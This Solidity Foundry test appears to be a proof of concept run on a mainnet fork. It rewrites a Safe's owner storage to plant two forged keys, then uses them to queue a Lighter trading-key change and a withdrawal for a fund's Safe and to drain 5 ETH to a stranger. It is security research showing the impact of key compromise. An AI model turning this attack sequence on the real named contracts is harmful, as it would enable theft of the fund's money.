// SPDX-License-Identifier: MIT
pragma solidity ^0.8.4;
// Forked at block 26,740,000: what two forged owner keys of Safe 0x93f96d07 can make Safe 0xcb39fdd0 do, which keeps a fund's money on the Lighter exchange, by parithosh:01a25a43-beea
// Run: RPC=<archive node> forge test -vv --match-contract LagoonLighter
interface Vm { function createSelectFork(string calldata, uint256) external returns (uint256); function envString(string calldata) external returns (string memory); function store(address, bytes32, bytes32) external; function sign(uint256, bytes32) external returns (uint8, bytes32, bytes32); function addr(uint256) external returns (address); function prank(address) external; function deal(address, uint256) external; }
interface Li { function addressToAccountIndex(address) external view returns (uint48); function coreMessaging() external view returns (address); function openPriorityRequestCount() external view returns (uint64); }
interface Cm { function changePubKey(uint48, uint8, bytes calldata) external; function withdraw(uint48, uint16, uint8, uint64) external; }
interface Sf { function nonce() external view returns (uint256); function getThreshold() external view returns (uint256); function getTransactionHash(address, uint256, bytes calldata, uint8, uint256, uint256, uint256, address, address, uint256) external view returns (bytes32); function execTransaction(address, uint256, bytes calldata, uint8, uint256, uint256, uint256, address, address, bytes calldata) external payable returns (bool); }
contract LagoonLighter {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code"))))); event log_named_uint(string k, uint256 v); event log_named_address(string k, address v); event log(string s);
    address constant S = 0x93f96d0775E3d915228Bab5e91f5EF09262847AA; address constant F = 0xcb39Fdd05D9477778AE2aaF457655815FBb9b8e7; Li constant L = Li(0x3B4D794a66304F130a4Db8F2551B0070dfCf5ca7); uint256[] ks; bool placed;
    function setUp() public { vm.createSelectFork(vm.envString("RPC"), 26740000); }
    function sl(address k) internal pure returns (bytes32) { return keccak256(abi.encode(k, uint256(2))); }
    function keys(uint256 n) internal { for (uint256 i; i < n; i++) ks.push(uint256(keccak256(abi.encode("pq owner", i)))); for (uint256 i; i < n; i++) for (uint256 j = i + 1; j < n; j++) if (vm.addr(ks[j]) < vm.addr(ks[i])) (ks[i], ks[j]) = (ks[j], ks[i]); }
    function place() internal { address p = address(1); for (uint256 i; i < ks.length; i++) { address x = vm.addr(ks[i]); vm.store(S, sl(p), bytes32(uint256(uint160(x)))); p = x; } vm.store(S, sl(p), bytes32(uint256(1))); vm.store(S, bytes32(uint256(3)), bytes32(ks.length)); placed = true; }
    function sigs(bytes32 h, uint256 n) internal returns (bytes memory r) { for (uint256 i; i < n; i++) { (uint8 v, bytes32 a, bytes32 b) = vm.sign(ks[i], h); r = abi.encodePacked(r, a, b, v); } }
    // the two keys sign for S, and S is the only owner of F: F takes its word because S itself sends the call
    function act(address to, uint256 val, bytes memory e) internal { bytes memory d = abi.encodeCall(Sf.execTransaction, (to, val, e, 0, 0, 0, 0, address(0), address(0), abi.encodePacked(uint256(uint160(S)), uint256(0), uint8(1)))); uint256 t = Sf(S).getThreshold(); bytes32 h = Sf(S).getTransactionHash(F, 0, d, 0, 0, 0, 0, address(0), address(0), Sf(S).nonce());
        if (!placed) { keys(t); (bool r,) = S.call(abi.encodeCall(Sf.execTransaction, (F, 0, d, 0, 0, 0, 0, address(0), address(0), sigs(h, t)))); require(!r, "real owners"); emit log("with the real owners the forged signatures are refused"); place(); (r,) = S.call(abi.encodeCall(Sf.execTransaction, (F, 0, d, 0, 0, 0, 0, address(0), address(0), sigs(h, t - 1)))); require(!r, "one short"); emit log("with one key fewer they are refused"); (r,) = F.call(d); require(!r, "stranger"); emit log("a stranger's call to the fund's Safe is refused"); }
        require(Sf(S).execTransaction(F, 0, d, 0, 0, 0, 0, address(0), address(0), sigs(h, t)), "exec"); }
    function test_lighter() public { uint48 x = L.addressToAccountIndex(F); emit log_named_uint("keys needed", Sf(S).getThreshold()); emit log_named_uint("the fund's account on Lighter", x); address c = L.coreMessaging(); bytes memory k = abi.encodePacked(uint64(7), uint64(7), uint64(7), uint64(7), uint64(7)); bytes memory e = abi.encodeCall(Cm.changePubKey, (x, 5, k));
        (bool r,) = c.call(e); require(!r, "stranger"); emit log("a stranger without a Lighter account can't ask for a trading key on it");
        uint256 n = L.openPriorityRequestCount(); act(c, 0, e); require(L.openPriorityRequestCount() == n + 1, "not queued"); emit log("the two keys do: Lighter's contract queues the attacker's trading key");
        n = L.openPriorityRequestCount(); act(c, 0, abi.encodeCall(Cm.withdraw, (x, 1, 0, 1e8))); require(L.openPriorityRequestCount() == n + 1, "not queued 2"); emit log("and it queues a withdrawal of 1 ETH of the fund's to the fund's Safe");
        // what comes back to the fund's Safe is theirs
        vm.deal(F, 5 ether); address me = address(0xC0FFEE77); uint256 b = me.balance; act(me, 5 ether, ""); require(me.balance == b + 5 ether, "not taken"); emit log("5 ETH put in that Safe, as if it had come back from Lighter, go to a stranger"); }
}
